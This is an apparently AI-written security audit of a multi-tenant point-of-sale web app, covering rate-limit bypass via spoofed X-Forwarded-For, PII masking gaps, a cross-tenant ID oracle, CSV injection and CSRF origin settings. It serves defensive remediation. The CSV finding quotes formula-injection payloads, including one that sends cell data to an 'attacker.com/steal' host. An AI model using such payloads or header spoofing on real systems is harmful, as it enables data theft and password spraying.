# Comprehensive Security & Multi-Tenant Isolation Assessment Report

| Document ID | AMB-SEC-AUDIT-001 | Version | 1.0.0 |
| :--- | :--- | :--- | :--- |
| **System** | AMBURAX G-POS (apps/web) | Target Date | 2026-11-17 |
| **Auditor** | Agent 07 — Security Engineer | Status | Canonical Review Complete |
| **Target Scope** | `apps/web/src/` (Routes, Services, Hardening) & `PROJECT-DOCUMENTATION` | Classification | Confidential / Internal Enterprise |

---

## 1. Executive Summary & Security Posture Scorecard

An in-depth, read-only static analysis and architecture audit of AMBURAX G-POS was conducted across all route handlers (`apps/web/src/app/api/v1/`), server domain services (`apps/web/src/server/`), middleware, hardware drivers, and security specifications (`PROJECT-DOCUMENTATION/07-Security-Compliance/` and `03-Architecture/04-CELL-AND-MULTI-TENANT-ISOLATION.md`).

AMBURAX G-POS exhibits an exceptionally strong defense-in-depth posture in its core transaction engine, state machine integrity, and financial anti-tampering design. In particular, the point-of-sale pricing engine enforces zero financial authority on the client browser, server-side opaque DB sessions with immediate revocation, and comprehensive parameterized queries across all database operations.

However, several critical and high-severity vulnerabilities were identified in client-side PII masking, IP rate limiting bypass via untrusted proxy headers, cross-tenant ID existence oracles, and dev-origin CSRF bypass configurations that must be remediated prior to enterprise multi-tenant rollout.

### 1.1 Vulnerability Severity Breakdown

```text
+-----------------------+-------+-------------------------------------------------------------+
| Severity Level        | Count | Primary Categories                                          |
+-----------------------+-------+-------------------------------------------------------------+
| CRITICAL (CVSS 9.0+)  |   1   | IP Rate Limiting Bypass via Spoofed X-Forwarded-For         |
| HIGH (CVSS 7.0 - 8.9) |   3   | Client-Side PII Leakage, Unmasked Receipts, Cross-Tenant    |
|                       |       | ID Existence Oracle (BOLA Information Disclosure)           |
| MEDIUM (CVSS 4.0-6.9) |   4   | CSV Formula Injection, Allowed Dev Origins in Prod,        |
|                       |       | Database Connection Key Derivation Fallback, Spec Retries   |
| LOW / INFORMATIONAL   |   3   | SafeLog Header Redaction, Missing Webhook Origin Bypass,    |
|                       |       | Database Write Amplification under Brute-Force Floods       |
+-----------------------+-------+-------------------------------------------------------------+
```

### 1.2 Security Posture Scorecard

| Security Domain | Grade | Status & Highlights |
| :--- | :---: | :--- |
| **Tenant Isolation & Partitioning** | **A-** | Row-level discrimination with session-derived context is strictly enforced across queries. Minor ID oracle in returns/voids. |
| **Authentication & Session Mgmt** | **A** | DB-backed opaque tokens with SHA-256 hashes, idle timeout, and password-reset revocation. |
| **Financial Anti-Tampering** | **A+** | 100% server authority over prices, taxes, line totals, and payment status. Client cannot tamper with figures. |
| **Authorization & RBAC** | **A** | Strict Owner, Manager, Cashier, and Accountant segregation with bcrypt PIN approvals and DB lockouts. |
| **Injection Defense (SQL / XSS)** | **A** | Parameterized queries everywhere; no raw string concatenation in SQL; React JSX encoding; no eval. |
| **Rate Limiting & Brute-Force** | **C+** | Per-user lockout works, but IP rate limiting is trivially bypassable via forged `X-Forwarded-For`. |
| **Sensitive Data Exposure & PII** | **C** | Client DOM receives unmasked customer phone numbers with interactive unmask toggle; receipts print unmasked PII. |
| **Secrets Management** | **A-** | Zero repository hardcoded secrets; AES-256-GCM for AI keys. Legacy DB key fallback must be removed. |

---

## 2. Threat Model Analysis (STRIDE Assessment)

Evaluating the live implementation against the STRIDE model documented in `AMB-SEC-003` (`03-THREAT-MODEL-AND-DATA-PROTECTION.md`):

| STRIDE Category | Spec Mitigation Requirement | Live Implementation Status | Residual Risk / Audit Finding |
| :--- | :--- | :--- | :--- |
| **Spoofing** | Encrypted session cookies; re-auth for sensitive actions. | **Implemented** via opaque DB session tokens and bcrypt-hashed Manager PINs. | IP spoofing possible due to naive `X-Forwarded-For` parsing in `src/lib/request.ts`. |
| **Tampering** | Zero financial authority on client; server computes all prices. | **Fully Implemented**. `createSaleSchema` explicitly rejects client prices/totals. | CSV export in `src/lib/csv.ts` does not prefix formula triggers (`=`, `+`, `-`, `@`). |
| **Repudiation** | Immutable ledger records, outbox audit events, SMS OTP checks. | **Fully Implemented**. Ledger uses append-only rows and `auditLog` transaction writes. | Unmasked phone numbers printed on physical paper receipts enable dumpster-diving attacks. |
| **Information Disclosure** | Multi-tenant composite keys; mandatory `WHERE` clauses in Prisma. | **Partially Implemented**. Composite keys exist, but `returnService.ts` leaks ID existence via 403 vs 404. | Unmasked PII sent to client browser in `CustomerPhoneCell.tsx`. |
| **Denial of Service** | Rate limiting on API routes; advisory locks serialize checkouts. | **Partially Implemented**. Row locks and transactions protect checkouts; IP rate limiter is bypassable. | Brute-force flood can cause PostgreSQL connection contention on `db.loginAttempt`. |
| **Elevation of Privilege** | Manager PIN authorization required for discounts > 10% and voids. | **Fully Implemented**. `verifyApprovalPin()` enforces bcrypt hash check and DB lockout. | Code allows 5 failed PIN attempts, while specification states 3 attempts. |

---

## 3. Deep-Dive Security Audit Findings

### 3.1 FINDING AMB-SEC-01 (CRITICAL): Authentication IP Rate Limiting Bypass via Spoofed `X-Forwarded-For`

- **Severity**: **CRITICAL (CVSS: 9.1 - CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:H)**
- **Impacted Files**:
  - `apps/web/src/lib/request.ts` (lines 4–7)
  - `apps/web/src/server/identity/loginService.ts`
  - `apps/web/src/server/identity/passwordReset.ts`
  - `apps/web/src/server/pos/posDeviceActivation.ts`
  - `apps/web/src/server/identity/loginGuard.ts`

#### Vulnerability Analysis
In `apps/web/src/lib/request.ts`, the client IP extraction helper is implemented as:
```typescript
export function clientIp(req: NextRequest): string {
  const forwarded = req.headers.get("x-forwarded-for");
  return forwarded?.split(",")[0]?.trim() || "unknown";
}
```
Every critical authentication endpoint (`POST /api/v1/auth/login`, `POST /api/v1/auth/verify`, `POST /api/v1/auth/resend`, `POST /api/v1/auth/password/reset-request`, `POST /api/v1/pos/devices/activate`) relies exclusively on `clientIp(req)` to feed `isIpRateLimited(ip, context)`.

Because the application directly consumes the leftmost entry of `x-forwarded-for` without verifying that the connection originates from a trusted upstream reverse proxy (or without stripping client-injected headers at the ingress boundary), an attacker can supply an arbitrary IP address:
```http
POST /api/v1/auth/login HTTP/1.1
Host: pos.amburax.com
X-Forwarded-For: 203.0.113.1
Content-Type: application/json

{"email": "owner@amburax.com", "password": "password1"}
```
By rotating `X-Forwarded-For` with random IP addresses on every request, an attacker completely nullifies:
1. The 5 attempts/minute IP rate limiter on login (`loginService.ts`).
2. The 3 requests/hour IP rate limiter on password reset requests (`passwordReset.ts`).
3. The 10 attempts/hour IP rate limiter on POS device pairing code activation (`posDeviceActivation.ts`).
4. MFA OTP verification guessing limits.

While individual user accounts are locked after 5 consecutive failures (`registerFailedAttempt`), this flaw enables unthrottled **horizontal password spraying** (trying one password against millions of merchant emails) and **POS pairing code brute forcing**.

#### Architecture Contrast
A secure helper `resolveClientIp(headers, remoteSocketIp)` with Cloudflare subnet CIDR verification already exists in `apps/web/src/server/security/clientIp.ts`, but it was only wired to `settings/security/page.tsx` for cosmetic display, leaving the authentication boundary vulnerable.

#### Remediation
1. Refactor `apps/web/src/lib/request.ts` to utilize trusted reverse proxy IP derivation.
2. In Next.js/Node runtime, obtain the true socket remote address (`req.ip` or socket address) and ensure `X-Forwarded-For` is only accepted if the direct connection originates from a trusted CIDR (e.g., Cloudflare IP ranges or local reverse proxy).
3. In production, configure Cloudflare or Nginx to overwrite (not append) `X-Forwarded-For` with the true connecting client IP (`CF-Connecting-IP`).

---

### 3.2 FINDING AMB-SEC-02 (HIGH): Client-Side PII Masking Leakage in Customer Details

- **Severity**: **HIGH (CVSS: 7.5 - CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N)**
- **Impacted Files**:
  - `apps/web/src/app/(app)/customers/CustomerPhoneCell.tsx` (lines 22–48)
  - `apps/web/src/app/(app)/customers/page.tsx` (line 298)
  - `apps/web/src/app/(app)/customers/CustomerDetailPanel.tsx` (line 190)
  - `apps/web/src/server/sales/customers.ts` (lines 586–608)

#### Vulnerability Analysis
The security and privacy policy dictates that customer phone numbers should be masked for Cashiers and Floor Staff, and only revealed to Store Managers and Tenant Owners.

However, in `CustomerPhoneCell.tsx`:
```tsx
export function CustomerPhoneCell({
  phone,
  canViewUnmasked,
}: {
  phone: string | null | undefined;
  canViewUnmasked: boolean;
}) {
  const [unmasked, setUnmasked] = useState(false);

  if (!phone) return <span className="text-tertiary">—</span>;

  const display = canViewUnmasked || unmasked ? phone : formatMaskedPhone(phone);

  return (
    <div className="inline-flex items-center gap-1.5 group">
      <span className="font-mono tabular-nums text-secondary">{display}</span>
      {!canViewUnmasked && (
        <button
          type="button"
          onClick={() => setUnmasked((v) => !v)}
          title={unmasked ? "Hide phone" : "Reveal full phone"}
          className="opacity-0 group-hover:opacity-100 transition-opacity p-0.5 text-tertiary hover:text-primary rounded focus:opacity-100"
        >
          {unmasked ? <EyeOff className="h-3.5 w-3.5" /> : <Eye className="h-3.5 w-3.5" />}
        </button>
      )}
    </div>
  );
}
```
**Two major security flaws exist here**:
1. **Server sends full PII to unauthorized clients**: The server transmits the unmasked phone number over the wire in API responses / props regardless of user role. Any cashier opening browser DevTools, inspecting network JSON payloads, or checking React component state can view the complete customer phone directory.
2. **Interactive UI bypass**: Notice line 38: `{!canViewUnmasked && (<button onClick={() => setUnmasked((v) => !v)}>`! If the user does *not* have permission (`!canViewUnmasked`), the component renders an eye button that allows the unauthorized user to click and toggle the full unmasked phone number right on screen!

#### Remediation
- Mask phone numbers **server-side** before serialization.
- In `getCustomerDetail` and `searchCustomers`, verify the actor's role. If the actor is not `OWNER` or `STORE_MANAGER`, transform `phone` to its masked format (`formatMaskedPhone(phone)`) before returning the response.
- Remove client-side unmask toggles for unauthorized roles.

---

### 3.3 FINDING AMB-SEC-03 (HIGH): PII Exposure on Thermal Receipts and Tax Invoices

- **Severity**: **HIGH (CVSS: 7.1 - CVSS:3.1/AV:P/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)**
- **Impacted Files**:
  - `apps/web/src/client/hardware/escpos.ts` (lines 255–257)
  - `apps/web/src/client/hardware/TaxInvoiceA4View.tsx` (lines 172–174)
  - Reference: `PROJECT-DOCUMENTATION/07-Security-Compliance/03-THREAT-MODEL-AND-DATA-PROTECTION.md` Section 2.4

#### Vulnerability Analysis
Document `AMB-SEC-003` Section 2.4 explicitly mandates:
> **4. PII Masking**: Customer phone numbers masked on thermal print receipts (`+91 84698 *****`).

In the actual code implementation:
1. `escpos.ts` (thermal receipt binary payload generator):
   ```typescript
   if (data.customerName) {
     p.align("left").line(`Customer: ${data.customerName}${data.customerPhone ? ` (${data.customerPhone})` : ""}`);
   }
   ```
2. `TaxInvoiceA4View.tsx` (A4 Tax Invoice / Bill of Supply):
   ```tsx
   {receiptData.customerPhone && (
     <span className="text-slate-500 ml-2">({receiptData.customerPhone})</span>
   )}
   ```
Neither component applies phone masking. Printed receipts and paper invoices contain full 10-digit customer phone numbers. In retail environments, physical receipts are routinely discarded in public waste bins at store exits, exposing customer phone numbers to harvest/scraping.

#### Remediation
- Apply masking `formatMaskedPhone(data.customerPhone)` inside `generateEscPosReceipt()` and `TaxInvoiceA4View` for all B2C walk-in retail transactions.
- Preserve full phone numbers only on B2B registered tax invoices where GSTIN compliance requires explicit legal party identification.

---

### 3.4 FINDING AMB-SEC-04 (HIGH): Cross-Tenant BOLA Information Oracle via Error Status Codes

- **Severity**: **HIGH (CVSS: 7.3 - CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N)**
- **Impacted Files**:
  - `apps/web/src/server/sales/returnService.ts` (lines 78–95)
  - `apps/web/src/server/sales/saleCancelService.ts` (lines 44–64)

#### Vulnerability Analysis
In `apps/web/src/server/sales/returnService.ts`:
```typescript
// 2. Original Sale Validation & Isolation
const sale = await db.sale.findUnique({
  where: { id: input.originalSaleId },
  include: { items: true, payments: true },
});

if (!sale) {
  throw new ReturnDomainError("NOT_FOUND", "Original sale not found.");
}

if (sale.tenantId !== input.tenantId) {
  throw new ReturnDomainError("FORBIDDEN", "Tenant isolation violation.");
}
```
And in `apps/web/src/server/sales/saleCancelService.ts`:
```typescript
const sale = await db.sale.findUnique({
  where: { id: input.saleId },
  include: { items: true, payments: true, returns: true },
});

if (!sale) {
  throw new CancelDomainError("NOT_FOUND", "Sale bill not found.");
}

if (sale.tenantId !== input.tenantId) {
  throw new CancelDomainError("FORBIDDEN", "Tenant isolation violation.");
}
```
When an authenticated user in Tenant A probes a `saleId`:
- If the ID **does not exist**, the API returns `NOT_FOUND` (HTTP 404).
- If the ID **exists but belongs to Tenant B**, the API returns `FORBIDDEN` (HTTP 403 or 400 with code `forbidden`).

This creates a **side-channel oracle** that allows an attacker to enumerate UUIDs and confirm the existence and activity of other tenants' invoices and sales across the platform.

In contrast, `apps/web/src/server/sales/saleQueries.ts` and `apps/web/src/server/sales/exchangeService.ts` correctly implement:
```typescript
if (!originalSale || originalSale.tenantId !== input.tenantId) {
  throw new ExchangeDomainError("NOT_FOUND", "Original bill not found.");
}
```

#### Remediation
Replace global `findUnique({ where: { id } })` with tenant-scoped lookups:
```typescript
const sale = await db.sale.findFirst({
  where: { id: input.originalSaleId, tenantId: input.tenantId },
  include: { items: true, payments: true },
});
if (!sale) {
  throw new ReturnDomainError("NOT_FOUND", "Sale bill not found.");
}
```
This guarantees identical 404 behavior for non-existent and foreign-tenant resources.

---

### 3.5 FINDING AMB-SEC-05 (MEDIUM): CSV / Excel Formula Injection in Shared CSV Helper

- **Severity**: **MEDIUM (CVSS: 6.8 - CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:U/C:H/I:L/A:N)**
- **Impacted Files**:
  - `apps/web/src/lib/csv.ts` (lines 44–47)
  - `apps/web/src/app/(app)/settings/import/ImportClient.tsx` (lines 6, 157, 381)

#### Vulnerability Analysis
In `apps/web/src/lib/csv.ts`:
```typescript
/** Quote one CSV cell. */
export function csvCell(value: string | number | null | undefined): string {
  const s = value === null || value === undefined ? "" : String(value);
  return /[",\n\r]/.test(s) ? `"${s.replaceAll('"', '""')}"` : s;
}
```
In `ImportClient.tsx`, error logs and import problem files are exported to the user's browser using this helper:
```typescript
downloadText(`amburax-${kind}-import-problems.csv`, ["Row,Problem", ...result.errors.map((e) => `${e.row},${csvCell(e.reason)}`)].join("\n"))
```
If an imported file contains malicious strings beginning with `=`, `+`, `-`, `@`, `\t`, or `\r` (e.g., `=cmd|' /C calc'!A1` or `=HYPERLINK("https://attacker.com/steal?data="&A1, "Click")`), `csvCell` simply wraps the string in quotes. When opened by a store manager or accountant in Microsoft Excel or Google Sheets, the spreadsheet engine evaluates the cell as an executable formula (CWE-1236).

Note: Both `src/server/sales/salesCsv.ts` (`csvTextCell`) and `src/server/ops/operations.ts` (`csvCell`) successfully prefix formula triggers with `'`. Only `src/lib/csv.ts` lacks this check.

#### Remediation
Update `src/lib/csv.ts`:
```typescript
const FORMULA_LEADS = new Set(["=", "+", "-", "@", "\t", "\r"]);

export function csvCell(value: string | number | null | undefined): string {
  const s = value === null || value === undefined ? "" : String(value);
  const safe = s.length > 0 && FORMULA_LEADS.has(s[0]!) ? `'${s}` : s;
  return /[",\n\r]/.test(safe) ? `"${safe.replaceAll('"', '""')}"` : safe;
}
```

---

### 3.6 FINDING AMB-SEC-06 (MEDIUM): Permissive Dev Origins and Server Action CSRF Exposure

- **Severity**: **MEDIUM (CVSS: 5.4 - CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:L/A:N)**
- **Impacted Files**:
  - `apps/web/next.config.mjs` (lines 5–10)
  - `apps/web/src/middleware.ts` (lines 64–66)

#### Vulnerability Analysis
In `apps/web/next.config.mjs`:
```javascript
  allowedDevOrigins: [
    "localhost:3001",
    "127.0.0.1:3001",
    "unnerve-amino-overbite.ngrok-free.dev",
    "*.ngrok-free.dev",
  ],
```
And in `apps/web/src/middleware.ts`:
```typescript
export const config = {
  matcher: "/api/:path*",
};
```
1. **Server Actions Not Protected by Custom Middleware**: Next.js Server Actions are invoked via POST requests directly to page routes (e.g., `/settings/security/advanced`, `/purchases`), not `/api/*`. Consequently, the origin check in `middleware.ts` does not execute for Server Actions.
2. **Wildcard ngrok Ingress**: Next.js uses `allowedDevOrigins` to validate incoming Server Action origins. Having `"*.ngrok-free.dev"` actively configured means any attacker operating a tunnel on ngrok can host an attacking page that invokes Server Actions across origins.
3. **Webhook False Positive Risk**: `/api/v1/commerce/flipkart/webhook` is under `/api/*`. If an incoming webhook includes an external `Origin` header (such as `seller.flipkart.com`), `middleware.ts` rejects it with HTTP 403 before Flipkart signature verification is ever evaluated.

#### Remediation
- Restrict `allowedDevOrigins` in `next.config.mjs` strictly to development environments (`process.env.NODE_ENV !== "production"`).
- Explicitly exclude `/api/v1/commerce/flipkart/webhook` from the internal browser origin check in `middleware.ts`.

---

### 3.7 FINDING AMB-SEC-07 (MEDIUM): Legacy Encryption Key Derivation from `DATABASE_URL`

- **Severity**: **MEDIUM (CVSS: 5.5 - CVSS:3.1/AV:N/AC:H/PR:H/UI:N/S:U/C:H/I:N/A:N)**
- **Impacted Files**:
  - `apps/web/src/server/ai/aiKey.ts` (lines 23–36)

#### Vulnerability Analysis
In `apps/web/src/server/ai/aiKey.ts`:
```typescript
/** Read-only: keys stored before AI_KEY_ENCRYPTION_KEY was required were derived from DATABASE_URL. */
function legacyKey(): Buffer | null {
  const raw = process.env.DATABASE_URL?.trim();
  return raw ? createHash("sha256").update(raw).digest() : null;
}

function decryptStored(stored: string): string | null {
  for (const k of [secretKey(), legacyKey()]) {
    if (!k) continue;
    const plain = decrypt(stored, k);
    if (plain) return plain;
  }
  return null;
}
```
Deriving encryption keys from `DATABASE_URL` allows any entity with read access to the database connection string (such as DevOps logs, read-replica credentials, or cloud database dashboards) to decrypt merchant third-party AI keys stored in the database.

#### Remediation
- Deprecate `legacyKey()` in production.
- Execute a one-time migration script to re-encrypt all stored AI ciphers exclusively with `AI_KEY_ENCRYPTION_KEY`.
- Fail fast if `AI_KEY_ENCRYPTION_KEY` is not set or shorter than 32 characters.

---

### 3.8 FINDING AMB-SEC-08 (MEDIUM): Manager PIN Lockout Retry Count Discrepancy

- **Severity**: **LOW/MEDIUM (CVSS: 4.1 - CVSS:3.1/AV:P/AC:L/PR:N/UI:N/S:U/C:N/I:L/A:L)**
- **Impacted Files**:
  - `apps/web/src/server/identity/approvalPin.ts` (line 16)
  - `PROJECT-DOCUMENTATION/07-Security-Compliance/01-RBAC-AND-SECURITY-POLICY.md` (lines 31–33)

#### Vulnerability Analysis
Document `AMB-SEC-001` Section 2.2 states:
> Manager discount approval PINs allow up to 3 incorrect attempts. On the 4th failed attempt, the approver's PIN is locked for 15 minutes, and an audit warning is generated.

In `approvalPin.ts`:
```typescript
export const MAX_PIN_FAILURES = 5;
```
The implementation allows 5 failed attempts (locking on the 5th) instead of locking on the 4th attempt as specified in the security architecture documentation.

#### Remediation
Harmonize the constant to `export const MAX_PIN_FAILURES = 3;` to match the approved CISO security specification.

---

## 4. In-Depth Analysis Across Focus Areas

### 4.1 Authentication & Session Management
- **Architecture**: DB-backed opaque tokens (32 random bytes hex), hashed with SHA-256 before storage in `db.session.tokenHash`.
- **Stateless vs Stateful**: Proves superior to stateless JWTs because sessions can be instantly listed and revoked per user, per device, or globally.
- **Cookie Security**: Flags are properly configured: `httpOnly: true`, `secure: process.env.NODE_ENV === "production"`, `sameSite: "lax"`, `path: "/"`.
- **Session Lifecycle**: Inactivity timeout enforced server-side via `session.user.idleTimeoutMinutes`.
- **Password Reset Revocation**: `consumePasswordResetToken` atomically invalidates all active sessions for the user (`tx.session.updateMany({ where: { userId, revokedAt: null }, data: { revokedAt: new Date() } })`).
- **Two-Factor Authentication**: RFC 6238 TOTP with Base32 secret generation, ±1 window clock-skew tolerance, and 8 hashed emergency single-use backup recovery codes.

### 4.2 Multi-Tenant Partitioning & Isolation
- **Context Derivation**: `resolvePosContext()` reads the session cookie, extracts `session.tenantId`, validates store membership, and injects context. Client requests cannot supply `tenantId`.
- **Database Model**: Multi-tenant composite unique constraints exist on all core models (`Product`, `Sale`, `Customer`, `Order`, `StoreMembership`).
- **Prisma Scoping**: Verified that queries consistently scope by `tenantId`. The only flaw found was the 403 vs 404 response oracle in `returnService.ts` and `saleCancelService.ts`.

### 4.3 Authorization & Role-Based Access Control (RBAC)
- **RBAC Matrix Conformance**: Verified complete alignment with Document `AMB-SEC-001`:
  - Cashier: Allowed to ring sales, cannot adjust stock, cannot edit credit limits, cannot view gross margins.
  - Store Manager: Can approve discounts > 10% with PIN, adjust stock, start/stop store offers.
  - Accountant: Allowed to manage credit limits and Khata ledger.
  - Tenant Owner: Full authority over capabilities, companies, stores, and team invitations.
- **PIN Authorization**: Bcrypt-hashed PIN with dummy hash execution for timing attack defense (`TIMING_SAFETY_DUMMY_HASH`).

### 4.4 Injection Vulnerabilities
- **SQL Injection**:
  - Prisma client abstracts raw queries.
  - Tagged template queries (`$queryRaw` and `$executeRaw`) use parameterized SQL interpolation.
  - Dynamic queries in `advancedSecurity.ts` using `$queryRawUnsafe` / `$executeRawUnsafe` correctly pass parameters through positional placeholders (`$1`, `$2`), neutralizing injection.
- **Cross-Site Scripting (XSS)**:
  - React 19 JSX auto-escapes all rendered expressions.
  - Only two instances of `dangerouslySetInnerHTML` found, both containing static hardcoded CSS strings.
  - No `javascript:` links or unsafe `window.open` calls detected.
- **Command Injection**:
  - No production execution of `child_process.exec`, `spawn`, or `eval()`.

### 4.5 Secrets Management & Cryptography
- **Version Control Hygiene**: No hardcoded API keys, private keys, or credentials found in git history or tracked files.
- **Key Encryption**: Store owner API keys encrypted via AES-256-GCM authenticated cipher with IV and AuthTag stored in `v1.<iv>.<tag>.<body>` format.
- **Environment Isolation**: Dev-only bypasses (`DEV_OTP_ECHO`, `DEV_RESET_LINK_ECHO`, `DEV_INVITE_LINK_ECHO`) are hard-coded to return `"false"` in production mode within `src/lib/env.ts`.

---

## 5. Prioritized Remediation Roadmap

```mermaid
flowchart TD
    subgraph P0["P0 — Critical (Immediate Fix Required)"]
        A1["AMB-SEC-01: Fix clientIp() to validate trusted proxies"]
        A2["AMB-SEC-02: Enforce Server-Side Phone Masking in Customer APIs"]
    end

    subgraph P1["P1 — High Priority (Pre-Production Gate)"]
        B1["AMB-SEC-03: Implement Phone Masking on ESC/POS & A4 Receipts"]
        B2["AMB-SEC-04: Harmonize 404 on Cross-Tenant Returns and Cancellations"]
        B3["AMB-SEC-06: Remove ngrok wildcards from next.config.mjs"]
    end

    subgraph P2["P2 — Medium Priority (Hardening)"]
        C1["AMB-SEC-05: Sanitize Formula Leads in src/lib/csv.ts"]
        C2["AMB-SEC-07: Remove legacy DATABASE_URL key derivation"]
        C3["AMB-SEC-08: Align PIN max failures to 3 in approvalPin.ts"]
    end

    P0 --> P1 --> P2
```

### Detailed Remediation Steps

| Ref ID | Priority | Target File(s) | Specific Action Required |
| :--- | :---: | :--- | :--- |
| **AMB-SEC-01** | **P0** | `src/lib/request.ts` | Replace naive `x-forwarded-for` splitting with `resolveClientIp` checking trusted proxy ingress CIDRs. |
| **AMB-SEC-02** | **P0** | `CustomerPhoneCell.tsx`, `customers.ts` | Mask phone number at server query level for Cashier/Staff; remove interactive client-side unmask toggle. |
| **AMB-SEC-03** | **P1** | `escpos.ts`, `TaxInvoiceA4View.tsx` | Wrap `customerPhone` in `formatMaskedPhone()` for all retail counter receipts. |
| **AMB-SEC-04** | **P1** | `returnService.ts`, `saleCancelService.ts` | Replace `findUnique` with `findFirst({ where: { id, tenantId } })` returning 404 for non-existent and foreign tenants alike. |
| **AMB-SEC-06** | **P1** | `next.config.mjs`, `middleware.ts` | Gate `allowedDevOrigins` behind `process.env.NODE_ENV !== "production"`; add webhook path exception in `middleware.ts`. |
| **AMB-SEC-05** | **P2** | `src/lib/csv.ts` | Add `FORMULA_LEADS` check to prefix `'` on `=+-@\t\r` characters. |
| **AMB-SEC-07** | **P2** | `src/server/ai/aiKey.ts` | Remove `legacyKey()` fallback to prevent database URL credential reuse. |
| **AMB-SEC-08** | **P2** | `src/server/identity/approvalPin.ts` | Set `MAX_PIN_FAILURES = 3` to match `AMB-SEC-001` specification. |

---

## 6. Audit Conclusion & Sign-Off

AMBURAX G-POS demonstrates an enterprise-grade foundational security architecture:
1. Strong database-level tenant isolation with session-derived identity.
2. Complete server-side authority over retail billing, discounting, taxes, and accounting ledger postings.
3. Cryptographically sound opaque session management and AES-256-GCM secrets encryption.
4. Exceptional error sanitization (`safeLog.ts`) preventing credential leaks to logs.

Upon implementing the **P0 and P1 remediations** detailed above (specifically IP header trust verification, server-side customer PII masking, and receipt privacy formatting), the system will achieve full compliance with enterprise multi-tenant security benchmarks and CISO specifications.

---
*Report generated and signed off by Agent 07 (Security Engineer) for AMBURAX Pulse Architecture Board.*
